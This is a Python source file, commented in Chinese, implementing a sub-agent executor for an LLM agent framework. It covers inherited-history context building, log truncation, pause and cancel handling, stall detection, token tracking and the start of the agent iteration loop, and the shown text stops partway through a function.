# -*- coding: utf-8 -*-
"""
子智能体执行器 - 独立运行子智能体任务，避免共享超长上下文
"""

import collections
import functools
import io
import os
import re
import threading
import time
import uuid
from contextlib import contextmanager
from dataclasses import replace
from typing import Any, Dict, List, Optional

import orjson
import orjson as json
from loguru import logger
from ...dependencies import dispatch

from ...dependencies import constants
PARAM_SCHEMA = constants.PARAM_SCHEMA
PROVIDER_MANAGED_KEYS = constants.PROVIDER_MANAGED_KEYS
QUOTA_EXCLUDE_KEYS = constants.provider_quota_exclude_keys
from ..context.budget import check_request_budget
from ..conversation.message_content import extract_reasoning_delta
from ..conversation.subagent_quote import visible_reply
from ...dependencies import startup_probe
from ..modelmeta.model_capabilities import (
    ABSOLUTE_FALLBACK_CEILING,
    get_caps_max_output_tokens,
    normalize_reasoning_effort,
    resolve_context_limit,
    resolve_max_output_tokens,
    resolve_model_capabilities,
)
from ..modelmeta.provider_profile import get_provider_profile, resolve_extra_headers
from ..modelmeta.selection import ContextWindow
from ...dependencies import tool_call_parser
from ...contracts.loop_policy import LoopDecision, LoopState
from ...contracts.request_control import MAX_SENDS, RequestControl
from ...dependencies import tools_results

# ========== 性能优化：预编译正则表达式 ==========
_THINKING_PATTERN = re.compile(r"<think>[\s\S]*?</think>")  # 过滤完整思考块
_TOOL_TAG_PATTERN = re.compile(r"<tool>[\s\S]*?</tool>")  # 过滤工具调用标签
_VALID_IDENTIFIER_PATTERN = re.compile(r"^[a-zA-Z_][a-zA-Z0-9_]*$")  # 验证标识符格式

# 仅作「上下文窗口」语义的键（P1-21 语义拆分后不再作为输出上限发出）。
# 这些键的 api_param 也是 "max_tokens"（历史字段名），若不排除会在通配分支里
# 与「最大输出」抢同一个 req_kwargs["max_tokens"]（按 dict 迭代序覆盖）。
_CONTEXT_WINDOW_ONLY_KEYS = frozenset({"最大Token", "上下文长度"})

# [用户裁决 #35] 上下文注入预算已拆除（_CONTEXT_INJECTION_RATIO /
# CHARS_PER_TOKEN / _compute_context_budget 随之删除）：父历史全文注入，
# 不做预算性丢弃；超模型窗口由 provider API 报错，后果自担。
# agent 配置的 inherit_history_budget_ratio 字段不再被读取（agent.py 字段
# 定义保留，属死配置，待统一清理）。
# 最终总结提示词兕底文案（激活策略无 final_summary_prompt 时使用，内容与原硬编码等价）
_FALLBACK_FINAL_SUMMARY_PROMPT = """

## 已达到最大迭代次数限制，请总结当前执行结果。

请整理并返回以下内容：
1. 已完成的工作
2. 关键发现和结论
3. 重要文件路径和数据
4. 待解决的问题（如有）

直接输出总结内容："""


# [H5] tool_result 日志预览上限。UI 完整视图本就只渲染前 2000 字符
# （session_card._format_content_full 同值截断），全文驻留 logs 无任何消费方，
# 却是任务日志内存膨胀主因（T13 实测重度 200 条 793MB/窗口，静置不回落）。
_LOG_RESULT_PREVIEW_CHARS = 2000

# [H5-2 补漏] ai_response/thinking 的 UI 完整视图上限（session_card.py 同值 10000）；
# tool_call.args 序列化字符串的 UI 上限（session_card 同值 3000）。日志侧先截，
# UI 显示逐字不变（UI 自己的截断分支不再触发，内容一致）。
_LOG_TEXT_PREVIEW_CHARS = 10000
_LOG_ARGS_PREVIEW_CHARS = 3000


def _cap_str(value, limit, tag):
    """超长字符串截断并附原长标记（非字符串原样返回）。"""
    if isinstance(value, str) and len(value) > limit:
        return value[:limit] + f"\n…（{tag}已截断，全文 {len(value)} 字符）"
    return value


def _cap_args_tree(obj, limit, depth=0):
    """递归截断 args（dict/list）中的超长字符串值，保持容器类型不变
    （UI 读侧对 args 做 orjson.dumps，类型契约不可破坏）。"""
    if depth > 4:
        return obj
    if isinstance(obj, str):
        if len(obj) > limit:
            return obj[:limit] + f"…（参数已截断，全文 {len(obj)} 字符）"
        return obj
    if isinstance(obj, dict):
        return {k: _cap_args_tree(v, limit, depth + 1) for k, v in obj.items()}
    if isinstance(obj, list):
        return [_cap_args_tree(v, limit, depth + 1) for v in obj]
    return obj


def _in_flight(method):
    """标记「有阻塞操作在途」：期间 stall 看门狗不得按日志静默误杀。

    长思考流式聚合、API 重试退避、长工具执行都是合法静默；退出时刷新活跃
    时间，避免用进入前的旧时间戳被下一拍判超时。装饰器保留可重入语义。
    """

    @functools.wraps(method)
    def wrapper(self, *args, **kwargs):
        with self._in_flight_phase():
            return method(self, *args, **kwargs)

    return wrapper


def _request_session_id(executor, task_id: str) -> str:
    """请求头用的会话标识：任务锁定的 session_id，缺失时退回 task_id。

    OpenCode Zen/Go 网关要求每个 LLM 请求带 x-opencode-session，缺头即 400
    MissingSessionID（2026-11 实测）；派发方不保证传 session_id（斜杠命令
    路径曾整条漏传），而任务 id 在同一任务内稳定，足以满足网关路由要求。
    """
    return getattr(executor, "_task_session_id", None) or task_id or ""


def _process_token() -> str:
    """本进程的稳定标识 ``<pid>@<启动时刻>``，供子线程库判定遗留轮次。

    同一进程内所有窗口与插件重载必须共用同一个值：换窗口时若标识不同，
    自己的轮次会被当成遗留轮次收尾。标识也不能只用随机串——多实例共用
    同一个库时，随机串只能说明「不是我」，无法说明对方进程是否还活着，
    正在执行的任务会被误判为崩溃遗留。带上进程启动时刻是为了防 pid 复用：
    复用的进程创建时刻必然不同，两者都匹配才算同一个进程。

    psutil 取不到启动时刻时写 0，读侧按「无法校验」处理（见
    ``AgentThreadStore._owner_alive``）。
    """
    try:
        import psutil

        started = psutil.Process().create_time()
    except Exception:  # noqa: BLE001 - 受限环境降级为不可校验
        return f"{os.getpid()}@0"
    return f"{os.getpid()}@{started:.3f}"


class SubAgentExecutor(dispatch.Worker):
    """子智能体执行器 - 独立线程运行子智能体任务"""

    process_id = _process_token()  # 同一进程的窗口和插件重载共用恢复标识
    finished_with_result = dispatch.Event()  # task_id, result
    error_occurred = dispatch.Event()  # task_id, error
    progress_updated = dispatch.Event()  # task_id, message
    tool_call_started = dispatch.Event()  # task_id, tool_name, args
    tool_result_received = dispatch.Event()  # task_id, tool_name, result, success
    token_usage_updated = dispatch.Event()  # task_id, prompt_tokens, completion_tokens, total_tokens
    thinking_received = dispatch.Event()  # task_id, reasoning_content
    # 重试状态（task_id, 文案）：API 失败进入退避时发射，供面板显示「第 N/M 次重试」。
    # 与 progress_updated 分开：后者是任务阶段播报，不能当状态位用。
    retry_status = dispatch.Event()
    # 稳定的运行阶段，供面板在模型静默、摘要和工具间隙显示当前工作。
    activity_updated = dispatch.Event()  # task_id, phase, detail
    # ★ T24：ask 行为权限请求（task_id, tool_name, arguments）→ 主线程弹窗
    permission_requested = dispatch.Event()

    def __init__(
        self,
        task_id: str,
        agent_name: str,
        task_description: str,
        llm_config: Dict,
        agent_manager: Any,
        model_profile: str = "",
        tool_executor: Any = None,
        parent_context: str = "",
        is_subagent_call: bool = True,  # 标记是否为被主智能体调用（通过 subagent_para）
        max_iterations: Optional[
            int
        ] = None,  # 轮数上限（per-agent steps 优先）；None=走激活策略（默认 subagent 策略 30）
        hook_policy_id: Optional[
            str
        ] = None,  # 子智能体域 hook 策略插件 id（plugins/system-hook-policies/hook_policies/）
    ):
        super().__init__()
        self.task_id = task_id
        self.agent_name = agent_name
        self.display_name = agent_name
        self.task_description = task_description
        self.llm_config = llm_config
        self.model_profile = str(model_profile or "")
        # perf(net): per-task 复用的 API client（None=未建）；任务结束由 run()
        # finally 在本 worker 线程内 close 置 None
        self._api_client = None
        # [B1] 增量 API 消息缓存（对齐 chat_worker 模式）：None=未建，建好后由
        # 写点增量 append；vision 标志与 cache 内容严格同步（_set_api_messages_cache
        # 是唯一授权写入口），拿不准回退拷贝，绝不把 image_ref 发给 provider。
        self._api_messages_cache: Optional[List[Dict[str, Any]]] = None
        self._api_cache_has_vision_refs: Optional[bool] = None
        self.agent_manager = agent_manager
        self.tool_executor = tool_executor
        self.parent_context = parent_context
        self.is_subagent_call = is_subagent_call  # 传递给提示词构建
        self.max_iterations = max_iterations  # 轮数上限（None=走激活策略）
        # 子智能体域 hook 策略：默认 None → 走 plugins/system-hook-policies/hook_policies/ 的
        # "subagent_default"（仅工具级 + Stop + PluginChanged）。可显式传 id 覆盖。
        self._hook_policy_id = hook_policy_id
        self._hook_policy_obj = None  # 懒解析缓存
        self._is_cancelled = False
        self._cancel_reason = "Task cancelled"
        # 线程级暂停。事件默认置位，暂停只会在 API/工具迭代边界生效，
        # 不会粗暴中断正在进行的网络请求或工具调用。
        self._resume_event = threading.Event()
        self._resume_event.set()
        self.thread_history = None
        self.thread_store = None
        self.waiting_for_parent = False
        self._parent_questions = []
        self._pending_answer = None
        self._last_result = None
        self._execution_error = None
        # 在途阶段（API/工具）计数：>0 表示阻塞操作正在执行，stall 看门狗豁免
        self._in_flight_depth = 0
        self._in_flight_since: Optional[float] = None
        # ★ T24：ask 权限等待（主线程弹窗响应后 set event，超时按拒绝）
        self._permission_event = threading.Event()
        self._permission_allow = False
        self._permission_answered = False
        self._start_time: Optional[float] = None  # Unix timestamp, 访问用 @property
        self._last_activity_time: float = time.time()  # 最后活跃时间戳（日志/API/工具），供外部 stall 检测
        self._activity_phase = ""
        self._activity_detail = ""
        # 日志存储: [{"type": "progress"|"thinking"|"ai_response"|"tool_call"|"tool_result"|"finish", "content": str, "timestamp": float}]
        # [T-005C] 有界窗口：原实现无上限 append（长任务 1000+ 条 × ≤2KB 常驻）。
        # 运行时仅保留最近 200 条，持久化历史从子线程事件读取。
        self._logs: "collections.deque[Dict[str, Any]]" = collections.deque(maxlen=200)
        self._tool_call_count = 0
        self._log_store_callback = None  # 日志存储回调
        self._get_history_messages = None  # 获取主智能体历史消息的回调
        # Token 用量追踪
        self._total_prompt_tokens: int = 0  # 累计 prompt tokens
        self._total_completion_tokens: int = 0  # 累计 completion tokens
        self._total_tokens: int = 0  # 累计总 tokens（用于计费统计）
        self._peak_total_tokens: int = 0  # 单次 API 调用的峰值总 tokens（反映上下文窗口压力）

    @property
    def total_tokens(self) -> int:
        """获取累计 token 总数（供 UI 显示）"""
        return self._total_tokens

    @property
    def start_time(self) -> Optional[float]:
        """获取任务开始时间戳（供 SubAgentManager 超时检测使用）"""
        return self._start_time

    @property
    def tool_call_count(self) -> int:
        """获取工具调用次数（供 SubAgentManager 使用）"""
        return self._tool_call_count

    @property
    def last_result(self) -> Optional[str]:
        """获取最终结果（供 SubAgentManager 使用）"""
        return self._last_result

    @property
    def execution_error(self) -> Optional[str]:
        """获取执行错误（供 SubAgentManager 使用）"""
        return self._execution_error

    def get_last_activity_time(self) -> float:
        """获取最后活跃时间戳（供 SubAgentManager stall 检测使用）"""
        return self._last_activity_time

    def get_in_flight_duration(self) -> Optional[float]:
        """当前在途操作已持续秒数；不在途返回 None（stall 看门狗据此豁免）。"""
        if self._in_flight_depth <= 0 or self._in_flight_since is None:
            return None
        return time.time() - self._in_flight_since

    @contextmanager
    def _in_flight_phase(self):
        """可重入在途区间。最外层进入记起点，最外层退出刷新活跃时间。"""
        self._in_flight_depth += 1
        if self._in_flight_depth == 1:
            self._in_flight_since = time.time()
        try:
            yield
        finally:
            self._in_flight_depth -= 1
            if self._in_flight_depth == 0:
                self._in_flight_since = None
                self._last_activity_time = time.time()

    def _set_activity(self, phase: str, detail: str = "") -> None:
        """Publish a deduplicated phase update for the task's visible status row."""
        phase = str(phase or "").strip()
        detail = str(detail or "").replace("\r", " ").replace("\n", " ").strip()
        if not phase:
            return
        # 相同阶段的流式事件不需要重复刷新 UI，但每个事件都代表真实活跃。
        # 必须先刷新看门狗时间，避免持续输出同阶段 token 时被判成静默。
        self._last_activity_time = time.time()
        if phase == self._activity_phase and detail == self._activity_detail:
            return
        self._activity_phase = phase
        self._activity_detail = detail
        try:
            self.activity_updated.emit(self.task_id, phase, detail)
        except Exception as exc:  # noqa: BLE001 - observability must not break execution
            logger.debug(f"[SubAgentWorker] 活动状态上报失败: {exc}")

    def set_log_store_callback(self, callback):
        """设置日志存储回调"""
        self._log_store_callback = callback

    def set_history_getter(self, getter: callable):
        """
        设置获取历史消息的回调。

        Args:
            getter: callable, 返回 List[Dict]，每个 dict 包含 role/content
        """
        self._get_history_messages = getter

    def cancel(self, reason: str = "Task cancelled"):
        """置取消标志并记录真因；worker 终态归档/信号统一读 _cancel_reason。

        旧调用方（cancel_task / stop_task）不传参，行为与改前一致。
        """
        # 仅首次置位写真因：stall 后窗口关闭等二次 cancel() 不得覆盖
        if not self._is_cancelled:
            self._cancel_reason = reason or "Task cancelled"
        self._is_cancelled = True
        self._resume_event.set()

    @property
    def is_paused(self) -> bool:
        """返回线程是否处于暂停态。"""
        return not self._resume_event.is_set() and not self._is_cancelled

    def pause(self) -> bool:
        """在下一次 API/工具迭代边界暂停执行。"""
        if self._is_cancelled or self.isFinished():
            return False
        self._resume_event.clear()
        self._last_activity_time = time.time()
        return True

    def resume(self) -> bool:
        """恢复已暂停的执行线程。"""
        if self._is_cancelled or self.isFinished():
            return False
        self._resume_event.set()
        self._last_activity_time = time.time()
        return True

    def _wait_if_paused(self) -> bool:
        """等待恢复，返回 False 表示任务已取消。"""
        while not self._resume_event.wait(0.2):
            if self._is_cancelled:
                return False
        return not self._is_cancelled

    def provide_answer(self, answer: str):
        self._pending_answer = answer

    def _build_inherited_context(self, agent, history_messages: List[Dict]) -> List[Dict]:
        """父历史全文注入（用户裁决 #35：不做预算性丢弃）。

        旧实现按 context budget × ratio（agent 配置 0.1~0.8）从最新向前填充、
        放不下整条丢弃；现改为完整注入全部历史，超模型窗口由 provider API
        报错（后果自担）。

        保留的清洗（请求合法性，非预算）：
        - 提取 role/content 原始格式（multimodal content 原样保留），支持
          API provider 的 prompt caching；
        - 空 str 内容的消息跳过（空消息会让部分 provider 报 400）；
          multimodal list 即使全空 text 也保留（与旧实现口径一致）。

        tool 角色不再跳过：旧注释「工具结果很长」表明跳过动机是省预算而非
        请求格式合法性（tool 是标准协议角色，与前置 assistant 的 tool_calls
        声明配对后完全合法）。父历史来自完整配对的会话消息，全文注入天然
        保住配对；inherit_history_count 截断可能从中间切开配对，悬空声明/
        孤立结果由调用处 truncate_messages_at 修复。

        Args:
            agent: Agent 配置对象（预算比例字段已废弃不再读取）
            history_messages: 主智能体的历史消息列表

        Returns:
            保留原始格式的消息列表（List[Dict]），无内容时返回空列表
        """
        if not history_messages:
            return []

        selected_messages = []
        for msg in history_messages:
            content = msg.get("content", "")
            # 带 tool_calls 声明的 assistant 不可因空 content 跳过——
            # 否则其 tool 结果悬空，provider 直接 400（配对合法性优先于清洗）
            has_declarations = bool(msg.get("tool_calls"))
            if isinstance(content, list):
                # multimodal（图文混合）原样保留
                pass
            elif isinstance(content, str):
                if not content and not has_declarations:
                    continue
            else:
                if not content and not has_declarations:
                    continue

            # [请求合法性] 浅拷贝原消息**整体**透传（role/content/tool_calls/
            # tool_call_id/thought_signature 等协议字段全保留）。旧实现重建
            # {role, content} 两键会剥掉 tool 配对字段 → 注入的 tool 消息
            # 无声明引用，provider 直接 400。
            selected_messages.append(dict(msg))

        return selected_messages

    def _add_log(self, log_type: str, content: str, extra: dict = None):
        """记录日志"""
        import time

        now = time.time()
        # [H5-2 补漏] ai_response/thinking 截 10000、tool_call 参数截 3000：
        # 与 session_card.py UI 显示上限逐字对齐，用户看到的内容不变；
        # 日志驻留从「全文」降为「预览」，与 tool_result 同语义。
        if log_type in ("thinking", "ai_response"):
            content = _cap_str(content, _LOG_TEXT_PREVIEW_CHARS, "内容")
        log_entry = {
            "type": log_type,
            "content": content,
            "timestamp": now,
        }
        if extra:
            if log_type == "tool_call" and isinstance(extra.get("args"), dict):
                capped = _cap_args_tree(extra["args"], _LOG_ARGS_PREVIEW_CHARS)
                # [T25] 单值截 3000 不够：multi_edit.edits 20 项 / subagent_para.tasks[]
                # 等多项容器叠加仍可几十 KB。总量判定：序列化超 2×3000 则整体替换
                # 为占位 dict（保持 JSON 可序列化，UI orjson.dumps 契约不破）。
                try:
                    if len(orjson.dumps(capped).decode()) > _LOG_ARGS_PREVIEW_CHARS * 2:
                        capped = {
                            "_truncated": True,
                            "_original_len": len(orjson.dumps(extra["args"]).decode()),
                            "_preview": orjson.dumps(capped).decode()[:_LOG_ARGS_PREVIEW_CHARS],
                        }
                except Exception:
                    pass  # 序列化兜底：极端不可序列化值保持逐值截断结果
                extra["args"] = capped
            log_entry.update(extra)
        # [H5] tool_result 全文驻留是日志膨胀主因：日志侧只存 2KB 级预览 +
        # 原始长度字段（便于定位最重工具）。执行链消息（raw_result）与此独立，
        # 模型拿到的仍是全文，子智能体行为不变；UI 完整视图本就只显示前
        # 2000 字符（session_card._format_content_full），显示内容不变。
        if log_type == "tool_result":
            _raw = log_entry.get("result")
            if isinstance(_raw, str) and len(_raw) > _LOG_RESULT_PREVIEW_CHARS:
                log_entry["result_original_len"] = len(_raw)
                log_entry["result"] = (
                    _raw[:_LOG_RESULT_PREVIEW_CHARS] + f"\n…（结果过长，已截断；全文 {len(_raw)} 字符）"
                )
        self._logs.append(log_entry)
        if getattr(self, "thread_store", None) is not None:
            self.thread_store.event(self.task_id, log_type, log_entry)
        # 每次输出日志都刷新活跃时间（供外部 stall 检测）
        self._last_activity_time = now
        # 实时保存到数据库
        log_callback = getattr(self, "_log_store_callback", None)
        if log_callback:
            try:
                log_callback(
                    self.task_id,
                    self.agent_name,
                    self.task_description,
                    "running",
                    None,
                    None,
                    self._logs,
                    self.get_summary(),
                )
            except Exception as e:
                logger.warning(f"[SubAgentExecutor] 实时保存日志失败: {e}")

    def get_logs(self) -> List[Dict]:
        """获取日志（有界窗口：最多尾部 200 条，见 _logs 初始化注释）。"""
        return list(self._logs)

    def get_summary(self) -> dict:
        """获取任务摘要"""
        import time

        elapsed = int(time.time() - self._start_time) if self._start_time else 0
        # 从 llm_config 提取模型名称
        _model = ""
        if isinstance(self.llm_config, dict):
            _model = str(self.llm_config.get("模型名称", "") or self.llm_config.get("model", "") or "")
        # token 显示（使用单次 API 调用的峰值，反映上下文窗口压力而非累计计费）
        _ctx_display = ""
        if self._peak_total_tokens > 0:
            t = self._peak_total_tokens
            _ctx_display = f"{t / 1000:.1f}K tokens" if t >= 1000 else f"{t} tokens"
        return {
            "task_id": self.task_id,
            "agent_name": self.agent_name,
            "display_name": self.display_name,
            "task_description": self.task_description,
            "tool_call_count": self._tool_call_count,
            "elapsed_seconds": elapsed,
            "result": self._last_result,
            "error": self._execution_error,
            "model_name": _model,
            "model_profile": self.model_profile,
            "context_usage": _ctx_display,
            "total_tokens": self._peak_total_tokens,
        }

    def run(self):
        import time

        from ...session_events import TurnEvents

        self._session_events = TurnEvents(getattr(self, "_task_session_id", ""), child=True)
        self._start_time = time.time()

        # [T15/M6] 退出期中断检查：atexit 收敛时尽快返回，不拖 wait(500)
        try:
            if self.isInterruptionRequested():
                self.cancel("Task interrupted before start")
                self._execution_error = self._cancel_reason
                self.error_occurred.emit(self.task_id, self._execution_error)
                return

            # 防御：确保 llm_config 是 dict
            if not isinstance(self.llm_config, dict):
                logger.warning(
                    f"[SubAgentExecutor] run() llm_config is not a dict: {type(self.llm_config).__name__}"
                )
                self.llm_config = {}

            agent = self.agent_manager.get_agent(self.agent_name)
            if not agent:
                # 必须发 error_occurred：裸 return 会让完成链（批次计数/汇总
                # 注入）永远等不到该任务的终态，批次通知永久缺席
                self._execution_error = f"Agent not found: {self.agent_name}"
                self.error_occurred.emit(self.task_id, self._execution_error)
                return

            # 子智能体被调用时 is_subagent_call=True，此时应该使用 subagent_constraints
            # 用于区分"主智能体通过 subagent_para 调用子智能体"的情况
            # 【修复】补 extra_context（project_root/project_name），
            # 让 read_project_notes / inject_skills_content 能正确注入项目笔记和技能配置
            _sub_workdir = ""
            _sub_project_name = ""
            try:
                backend = getattr(self.tool_executor, "_backend", None) if self.tool_executor else None
                session_id = str(getattr(self, "_task_session_id", "") or "")
                get_workdir = getattr(backend, "get_session_workdir", None)
                if session_id and callable(get_workdir):
                    _sub_workdir = get_workdir(session_id) or ""
                elif self.tool_executor and hasattr(self.tool_executor, "get_workdir"):
                    _sub_workdir = self.tool_executor.get_workdir() or ""
            except Exception:
                pass
            try:
                from ...dependencies import base_settings

                _sub_project_name = base_settings().llm_project_name.value or "DriFoxx"
            except Exception:
                pass
            system_prompt = self.agent_manager.get_agent_system_prompt(
                self.agent_name,
                is_subagent_call=self.is_subagent_call,
                extra_context={
                    "project_root": _sub_workdir,
                    "project_name": _sub_project_name,
                },
            )
            # 传入当前窗口的 builtin_tools 实例，确保 is_in_team 检查使用正确窗口的 team_window_id
            _bt = self.tool_executor._builtin_tools if self.tool_executor else None
            tools = self.agent_manager.get_agent_tools_schema(
                self.agent_name, is_subagent_call=self.is_subagent_call, builtin_tools=_bt
            )
            self._runtime_grant = self._delegate(tools)
            # ★ T24（按产品指示修订）：**不做** controller schema 过滤——
            # 工具定义保持静态完整（prompt 缓存稳定），禁用/询问全部由
            # 执行层 _check_ui_tool_permission 实时控制（UI 调整立即生效）。

            # 基于 context budget 构建主智能体历史上下文注入（返回消息对象列表）
            inherited_messages = []
            if self.thread_history is None and agent.inherit_history and getattr(self, "_get_history_messages", None):
                try:
                    history_messages = self._get_history_messages() or []
                    if history_messages:
                        # 根据 inherit_history_count 限制消息数量
                        if agent.inherit_history_count is not None:
                            history_messages = history_messages[-agent.inherit_history_count :]
                            # [请求合法性] count 截断可能从 assistant(tool_calls) 与其
                            # tool 结果之间切开，留下悬空声明/孤立结果 → provider 400。
                            # 旧实现靠「tool 全跳过」掩盖；全文注入后必须修配对
                            # （保留 [0..末尾] 全部消息，仅剥悬空声明/孤立结果）。
                            try:
                                from ..conversation.message_content import truncate_messages_at

                                history_messages = truncate_messages_at(history_messages, len(history_messages) - 1)
                            except Exception as repair_err:
                                logger.warning(f"[SubAgentExecutor] 截断配对修复失败（按原样注入）: {repair_err}")

                        inherited_messages = self._build_inherited_context(agent, history_messages)
                except Exception as e:
                    logger.warning(f"[SubAgentExecutor] 获取历史消息失败: {e}")

            # 过滤父智能体上下文中的 <tool> 和 <think> 标签，避免污染子智能体的工具调用格式
            sanitized_context = _TOOL_TAG_PATTERN.sub("", self.parent_context)
            sanitized_context = _THINKING_PATTERN.sub("", sanitized_context)

            # 构建子智能体消息列表（4层结构，实现 prompt caching）
            messages = []
            # Layer 1: 继承的主智能体消息（原始 message 格式，完整保留 role/content）
            #          相同前缀可被 API provider 缓存，提升后续调用性能
            messages.extend(inherited_messages)
            # Layer 2: 父智能体说明
            messages.append({"role": "system", "content": f"## 父智能体说明\n{sanitized_context}"})
            # Layer 3: 子智能体提示词（作为最后一条 system 消息，权重最高）
            profile_note = (
                f"\n\n## 模型档案\n当前调度档案 ID：{self.model_profile}。"
                "该信息只用于说明本次调度，不改变任务目标。"
                if self.model_profile
                else ""
            )
            messages.append({"role": "system", "content": system_prompt + profile_note})
            # Layer 4: 子任务
            messages.append({"role": "user", "content": f"## 子任务\n{self.task_description}"})

            if self.thread_history is not None:
                messages = [*self.thread_history, messages[-1]]
                self.thread_history = None

            self._add_log("progress", f"开始执行子任务: {self.display_name}")
            self.progress_updated.emit(self.task_id, f"开始执行子任务: {self.display_name}")

            # 执行异常不得伪装成结果字符串：那会让 _execution_error 保持为空，
            # 完成链据此判 success=True，会话卡显示绿色「✅ 执行结果」而正文是
            # 「执行出错: xxx」，主智能体也收到 ✅ 的完成通知。异常一律上抛给
            # run() 最外层 except，由 error_occurred 出口统一结算（DB 落 error 态）。
            while True:
                try:
                    result = self._execute_agent_loop(messages, tools, self.llm_config) or "无执行结果"
                except Exception:
                    if self._is_cancelled:
                        break  # 流或退避被打断，统一按 cancel(reason) 归档。
                    raise
                if self.thread_store is None or not self._wait_if_paused():
                    break
                if self.thread_store.finish_if_drained(self.task_id, result):
                    break
                # 收尾时仍有父会话投递的消息。沿用完整检查点，继续同一轮。
                messages = self.thread_store.messages(self.task_id)
                self._consume_thread_input(messages)

            if self._is_cancelled:
                # 被取消时也要发射错误信号，让管理器知道任务已结束。
                # 真因来自 cancel(reason)：stall / 窗口关闭 / 手动中止各有文案，
                # 不得再统一覆写成 "Task cancelled"，否则会话卡只剩笼统失败。
                cancel_error = getattr(self, "_cancel_reason", None) or "Task cancelled"
                self._execution_error = cancel_error
                logger.info(
                    f"[SubAgentExecutor] Task {self.task_id} ({self.agent_name}) cancelled "
                    f"({cancel_error}), emitting error_occurred"
                )
                if self._log_store_callback:
                    try:
                        self._log_store_callback(
                            self.task_id,
                            self.agent_name,
                            self.task_description,
                            "cancelled",
                            "",
                            cancel_error,
                            self._logs,
                            self.get_summary(),
                        )
                    except Exception as e:
                        logger.warning(f"[SubAgentExecutor] 保存取消状态失败: {e}")
                self.error_occurred.emit(self.task_id, cancel_error)
                return

            # 直接使用执行结果（迭代结束时已自动总结）
            self._last_result = result

            # 任务完成，保存最终状态
            if self._log_store_callback:
                try:
                    self._log_store_callback(
                        self.task_id,
                        self.agent_name,
                        self.task_description,
                        "finished",
                        self._last_result,
                        None,
                        self._logs,
                        self.get_summary(),
                    )
                except Exception as e:
                    logger.warning(f"[SubAgentExecutor] 保存完成状态失败: {e}")

            self.finished_with_result.emit(self.task_id, self._last_result)

        except Exception as e:
            logger.exception(f"[SubAgentExecutor] run() error: {e}")
            # 与旧文案保持一致（会话卡/注入链路的历史识别口径含该前缀），
            # 同时作为 _execution_error 唯一真值：完成链靠它判失败。
            self._execution_error = f"执行出错: {e}"
            # 任务出错，保存错误状态
            if self._log_store_callback:
                try:
                    self._log_store_callback(
                        self.task_id,
                        self.agent_name,
                        self.task_description,
                        "error",
                        None,
                        self._execution_error,
                        self._logs,
                        self.get_summary(),
                    )
                except Exception as e:
                    logger.warning(f"[SubAgentExecutor] 保存错误状态失败: {e}")
            self.error_occurred.emit(self.task_id, self._execution_error)
        finally:
            if grant := getattr(self, "_runtime_grant", None):
                grant.close()
            if self.thread_store is not None and (self._is_cancelled or self._execution_error):
                try:
                    self.thread_store.finish(
                        self.task_id, "cancelled" if self._is_cancelled else "error", self._execution_error
                    )
                except Exception:
                    logger.exception("[SubAgentExecutor] 子线程终态保存失败")
            # perf(net): 任务结束（正常/异常/取消）在本 worker 线程内关闭复用
            # client——openai SDK 的 __del__ 同步 close 连接池，留到主线程 gc
            # 析构会把关闭开销整个跑在主线程（chat_worker 实测 695ms 卡顿）
            client = self._api_client
            self._api_client = None
            if client is not None:
                try:
                    client.close()
                except Exception as e:  # noqa: BLE001 — 关闭失败不影响收尾
                    logger.debug(f"[SubAgentExecutor] 关闭 API client 失败: {e}")

    def send_parent(self, kind, message):
        if self.thread_store is None or self._is_cancelled:
            raise ValueError("当前子任务没有可用的父会话")
        if isinstance(message, str):
            message = visible_reply(message)
        event_id = self.thread_store.publish(self.task_id, kind, message)
        if kind == "question":
            self._parent_questions.append(event_id)
        return {"event_id": event_id, "kind": kind}

    def _await_parent_answers(self, messages):
        # 工具调用和结果完成配对、检查点落库后再等答复。挂起期间可暂停或停止。
        self.waiting_for_parent = True
        try:
            for question_id in self._parent_questions:
                while self._wait_if_paused():
                    revision = self.thread_store.revision
                    answer = self.thread_store.question_answer(question_id)
                    if answer is not None:
                        msg = {"role": "user", "content": answer, "_parent_question_id": question_id}
                        messages.append(msg)
                        self.thread_store.checkpoint(self.task_id, messages)
                        self._append_to_api_cache([msg])
                        break
                    self.thread_store.wait_change(revision, 0.5)
                if self._is_cancelled:
                    return
        finally:
            self._parent_questions.clear()
            self.waiting_for_parent = False
            self._last_activity_time = time.time()

    def _consume_thread_input(self, messages):
        pending, cursor = self.thread_store.pending(self.task_id)
        if pending:
            messages.extend(pending)
            # 消息与游标一起落库，崩溃恢复时不会重复消费。
            self.thread_store.checkpoint(self.task_id, messages, cursor)
        return pending

    def _execute_agent_loop(self, messages: List[Dict], tools: List[Dict], llm_config: Dict) -> str:
        """执行子智能体对话循环"""
        current_messages = messages.copy()
        # [方案 A] 继承历史的 image_ref 块携带真实落盘 session_id（revive 后丢失），
        # 在首次 serialize 前收集作为 revoke 的候选目录
        self._vision_session_ids = self._collect_vision_session_ids(current_messages)
        # [B1] loop 基线：一次性全量建缓存（此后写点增量 append；写点挂钩
        # 依赖 cache 已建，首轮 _make_api_call 即命中，后续轮免全量 serialize）。
        store = getattr(self, "thread_store", None)
        if store is not None:
            store.checkpoint(self.task_id, current_messages)
        self._set_api_messages_cache(self._serialize_for_api(current_messages).messages)
        response_content = ""
        iteration_count = 0
        # 工具「本轮收尾」请求（ToolResult.end_turn），每次任务重置
        self._end_turn_requested = False
        # LoopPolicy：轮数上限（per-agent steps 优先，激活策略兜底，默认 30）
        round_limit = self._resolve_round_limit()
        window = ContextWindow(llm_config)

        from ...contracts.agent_runtime import AgentStep, AgentTurn
        from ...registries.agent_runtime_registry import resolve_runtime
        from . import runtime_audit

        tool_calls = []

        def infer():
            nonlocal response_content, iteration_count, llm_config, tool_calls
            if not self._wait_if_paused():
                response_content = ""
                return None
            if store is not None:
                pending = self._consume_thread_input(current_messages)
                if pending:
                    self._append_to_api_cache(pending)

            llm_config = window.refresh(llm_config)
            self.llm_config = llm_config
            # 每次迭代开始前刷新活跃时间（即将调 API，算作活跃）
            self._last_activity_time = time.time()

            # LoopPolicy：轮数上限判定 + 策略门控（默认 subagent 策略到限即停，
            # 插件策略可改判 CONTINUE 放行进入正常轮次）
            iteration_count += 1
            if round_limit is not None and iteration_count > round_limit:
                _lp_state = LoopState(round_count=iteration_count)
                if self._loop_policy().should_continue(_lp_state) is not LoopDecision.CONTINUE:
                    self._add_log("progress", f"已达到最大迭代次数 ({round_limit})，强制结束并总结")
                    final_summary_prompt = self._final_summary_prompt()
                    current_messages.append({"role": "user", "content": final_summary_prompt})
                    self._append_to_api_cache([current_messages[-1]])
                    # 强制续命前也触发 PreAssistantMessage（与正常轮次一致）
                    self._trigger_hook_sync("PreAssistantMessage", current_messages)
